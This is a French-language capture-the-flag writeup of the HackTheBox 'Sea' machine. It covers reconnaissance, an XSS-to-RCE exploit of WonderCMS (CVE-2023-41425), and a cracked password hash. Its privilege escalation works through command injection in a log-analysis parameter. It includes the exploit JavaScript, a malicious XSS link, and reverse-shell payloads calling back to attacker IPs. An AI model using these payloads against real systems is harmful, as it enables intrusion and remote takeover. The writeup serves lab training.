---
description: >-
  Sea HackTheBox Easy Linux machine writeup covering XSS, LFI, CVE exploitation, and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Sea HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Sea" %}

{% hint style="warning" %}
**Skills**:

* Wonder CMS Explotation
* CSRF Vulnerability
* (XSS to RCE)
* Port Forwarding
* (LFI - RCE) Log Poisoning Vulnerability
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1401).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1402).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.28 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1403).png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80)

<figure><img src="../../../.gitbook/assets/image (1404).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,22 10.10.11.28 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1405).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1407).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1406).png" alt=""><figcaption></figcaption></figure>

**Découverte d’un site de contact :**

<figure><img src="../../../.gitbook/assets/image (1390).png" alt=""><figcaption></figcaption></figure>

**Vérification des communications entre le serveur et le site :**\
Nous avons trouvé une partie du site dédiée aux contacts. Nous vérifions si le serveur envoie des trames à ce site.

<figure><img src="../../../.gitbook/assets/image (1392).png" alt=""><figcaption></figcaption></figure>

**Réception d’une trame sur notre serveur web :**\
Pour capturer cette trame, nous mettons en place un serveur HTTP simple avec Python :

```bash
python3 -m http.server 555
```

<figure><img src="../../../.gitbook/assets/image (1391).png" alt=""><figcaption></figcaption></figure>

**Interception de la requête avec** [burpsuite ](../../../hacking-tools/burpsuite.md)**:**\
Nous interceptons la requête avec Burp Suite pour analyser les communications.

## **Possible** [**SSRF**](../../../web/ssrf/)**:**

#### Nous tentons de lister les services internes en utilisant une attaque SSRF, en modifiant le paramètre de requête :

```bash
&website=http:127.0.0.1
```

<figure><img src="../../../.gitbook/assets/image (1393).png" alt=""><figcaption></figcaption></figure>

**Découverte des ports internes avec Intruder :**\
Nous utilisons Burp Suite Intruder pour effectuer une attaque par force brute et découvrir les ports internes ouverts.

<figure><img src="../../../.gitbook/assets/image (1394).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1395).png" alt=""><figcaption></figcaption></figure>

**Filtrage des réponses :**\
Nous filtrons les réponses en fonction de leur taille pour identifier celles qui sont pertinentes mais toutes sont les mêmes.

<figure><img src="../../../.gitbook/assets/image (1396).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Wonder ([CSRF](../../../web-vulnerabilities/owasp-top-10-vulnerabilities/vulnerability-cross-site-request-forgery-csrf/)): (XSS to RCE) <a href="#vulnerabilite-chamilo-gestionnaire-de-contenu" id="vulnerabilite-chamilo-gestionnaire-de-contenu"></a>

**Recherche de répertoires :**\
Nous utilisons Gobuster pour rechercher des répertoires sur le site :

```bash
gobuster dir -u http://sea.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Cela nous retourne le répertoire **/themes** avec un code de redirection 301.

<figure><img src="../../../.gitbook/assets/image (1397).png" alt=""><figcaption></figcaption></figure>

**Exploration du répertoire themes :**\
Nous poursuivons la recherche en ajoutant le chemin découvert à l'URL et en explorant le répertoire **/themes**

```bash
gobuster dir -u http://sea.htb/themes/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Nous trouvons le sous-répertoire **/bike**.

<figure><img src="../../../.gitbook/assets/image (1398).png" alt=""><figcaption></figcaption></figure>

**Filtrage par extensions de fichiers :**\
ous utilisons _ffuf_ pour filtrer les fichiers avec certaines extensions (php, html, png, etc.) dans le répertoire **/bike** :

```bash
ffuf -c -w /usr/share/SecLists/Discovery/Web-Content/quickhits.txt -u "http://sea.htb/themes/bike/FUZZ" -t 200 -fc 403
```

Cette commande nous permet de trouver un fichier nommé **README.md**

<figure><img src="../../../.gitbook/assets/image (1399).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un fichier `README.md` qui indique que le serveur utilise un thème appelé "WONDER", qui est un CMS.

<figure><img src="../../../.gitbook/assets/image (1400).png" alt=""><figcaption></figcaption></figure>

En recherchant des vulnérabilités liées à ce CMS, nous découvrons une faille permettant l'exécution de code à distance (RCE) via une injection XSS.

{% embed url="https://github.com/prodigiousMind/CVE-2023-41425?tab=readme-ov-file" %}

**Code JavaScript pour obtenir un shell :**\
Le code JavaScript suivant permet de télécharger un fichier ZIP malveillant contenant un script de shell inversé, puis de l'exécuter sur le serveur :

```javascript
// the server has some issue resolving domain name with JavaScript
// we can just provide the target URL as required parameter
var whateverURL = "http://sea.htb"; 
var token = document.querySelectorAll('[name="token"]')[0].value;
// modify the ZIP file path serving on HTTP server
var urlRev = whateverURL+"/?installModule=http://10.10.14.89:8000/whatever.zip&directoryName=violet&type=themes&token=" + token;
var xhr3 = new XMLHttpRequest();
xhr3.withCredentials = true;
xhr3.open("GET", urlRev);
xhr3.send();
xhr3.onload = function() {
 if (xhr3.status == 200) {
   var xhr4 = new XMLHttpRequest();
   xhr4.withCredentials = true;
   // visit rev.php inside the uploaded ZIP file
   xhr4.open("GET", whateverURL+"/themes/whatever/rev.php");
   xhr4.send();
   xhr4.onload = function() {
     if (xhr4.status == 200) {
       var ip = "10.10.14.89";
       var port = "4444";
       var xhr5 = new XMLHttpRequest();
       xhr5.withCredentials = true;
       // trigger reverse shell script and provide listner ip & port
       xhr5.open("GET", whateverURL+"/themes/whatever/rev.php?lhost=" + ip + "&lport=" + port);
       xhr5.send();
     }
   };
 }
};
```

**Installation du script d'exploitation pour la vulnérabilité (CVE-2023-41425) :**

```bash
git clone https://github.com/prodigiousMind/CVE-2023-41425
cd CVE-2023-41425
```

Nous exécutons le script d'exploitation :

```bash
python3 exploit.py http://sea.htb/loginURL 10.10.14.89 4444
```

Le script ci-dessus envoie une requête à notre serveur sur le port 8000 via un fichier `xss.js`, nous accordant un accès RCE et le contrôle de la machine cible.

<figure><img src="../../../.gitbook/assets/image (2274).png" alt=""><figcaption></figcaption></figure>

**Étape finale :**

Nous devons envoyer le lien XSS à l'administrateur via le formulaire de `contact.php` pour l'inciter à cliquer sur le lien malveillant :

{% code fullWidth="true" %}
```
http://sea.htb/index.php?page=loginURL?"></form><script+src="http://10.10.14.89:8000/xss.js"></script><form+action="
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2267).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2268).png" alt=""><figcaption></figcaption></figure>

**Mise en écoute avec Netcat :**\
Nous nous mettons à l'écoute sur le port 4444:

```bash
nc -nlvp 4444
```

<figure><img src="../../../.gitbook/assets/image (2273).png" alt=""><figcaption></figcaption></figure>

#### Une fois que vous avez accès au serveur Linux, voici les commandes à effectuer pour le traitement en terminal : <a href="#une-fois-que-vous-avez-acces-au-serveur-linux-voici-les-commandes-a-effectuer-pour-le-traitement-en" id="une-fois-que-vous-avez-acces-au-serveur-linux-voici-les-commandes-a-effectuer-pour-le-traitement-en"></a>

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable. <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

## Privilege Escalation:

En tant qu'utilisateur _www-data_, nous allons filtrer le contenu en utilisant la commande `find` pour rechercher uniquement les fichiers contenant le mot "**password**" dans le répertoire du serveur web `/var/www/sea`.

```bash
find /var/www/sea -type f -exec grep -Hn "password" {} \
```

Nous trouvons un mot de passe chiffré dans le fichier `database.js` :

`$2y$10$iOrk210RQSAzNCx6Vyq2X.aJ/D.GuE4jRIikYiWrD3TM/PjDnXm4q`

<figure><img src="../../../.gitbook/assets/image (2275).png" alt=""><figcaption></figcaption></figure>

Pour déchiffrer ce mot de passe, nous utilisons l'outil **John the Ripper** avec le fichier de dictionnaire `rockyou.txt` :

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../../.gitbook/assets/image (2277).png" alt=""><figcaption></figcaption></figure>

Le mot de passe déchiffré est mychemicalromance

Nous allons maintenant essayer de nous connecter avec les deux utilisateurs disponibles dans le système : "geo" et "amays".

<figure><img src="../../../.gitbook/assets/image (2276).png" alt=""><figcaption></figcaption></figure>

Le mot de passe pour l'utilisateur **amays** est correct.

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (2278).png" alt="" width="563"><figcaption></figcaption></figure>

En analysant les communications du réseau interne, nous avons trouvé que le port 8080 était utilisé :

```bash
netstat -ano
netstat -nltp
```

<figure><img src="../../../.gitbook/assets/image (1378).png" alt=""><figcaption></figcaption></figure>

Nous allons donc rediriger le port du serveur 8080 vers notre machine attaquante via SSH en utilisant un renvoi de ports, depuis le port 8888 :

```bash
ssh -L 8888:localhost:8080 amay@10.10.11.28
```

Une fois connecté, nous trouvons un panel de login.

<figure><img src="../../../.gitbook/assets/image (1379).png" alt=""><figcaption></figcaption></figure>

Avec les identifiants de l'utilisateur `amay` : `mychemicalromance`, nous réussissons à nous connecter à un système de monitoring.

<figure><img src="../../../.gitbook/assets/image (1380).png" alt=""><figcaption></figcaption></figure>

Nous pouvons observer les journaux de connexion de `root`.

<figure><img src="../../../.gitbook/assets/image (1381).png" alt=""><figcaption></figcaption></figure>

En interceptant la requête avec BurpSuite, nous remarquons qu'elle affiche le contenu du fichier `/var/log/apache2/access.log` de manière plus structurée.

<figure><img src="../../../.gitbook/assets/image (1383).png" alt=""><figcaption></figcaption></figure>

Ce fichier ne peut être ouvert que par l'utilisateur `root`.

<figure><img src="../../../.gitbook/assets/image (1384).png" alt=""><figcaption></figcaption></figure>

### Vulnerability [(LFI - RCE) Log Poisoning](../../../web-vulnerabilities/owasp-top-10-vulnerabilities/vulnerability-local-file-inclusion-to-remote-code-execution-lfi-to-rce/):

Si nous essayons de lister un fichier comme `/etc/passwd`, par exemple :

```
log_file=/etc/passwd  &analyze_log=/etc/passwd
```

Le fichier est listé :)

<figure><img src="../../../.gitbook/assets/image (1385).png" alt=""><figcaption></figcaption></figure>

Nous allons ensuite essayer de lire le fichier contenant le flag `root` et nous observons qu'il est possible d'exécuter des commandes (comme `id`) :

```bash
log_file=/root/root.txt;id;----&analyze_log=/root/root.txt
```

<figure><img src="../../../.gitbook/assets/image (1386).png" alt=""><figcaption></figcaption></figure>

### **Accès total (reverse shell):**

Pour obtenir un reverse shell, nous exécutons la commande suivante :

{% code fullWidth="false" %}
```bash
bash -c "bash -i >%26 /dev/tcp/192.168.71.128/443 0>%261"
```
{% endcode %}

{% code overflow="wrap" fullWidth="true" %}
```
log_file=/root/root.txt;bash -c "bash -i >& /dev/tcp/10.10.14.89/443 0>&1";---&analyze_log=/root/root.txt
```
{% endcode %}

Ensuite, nous nous mettons en écoute avec `nc` :

```bash
nc -nvlp 443
```

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1388).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1389).png" alt="" width="520"><figcaption></figcaption></figure>
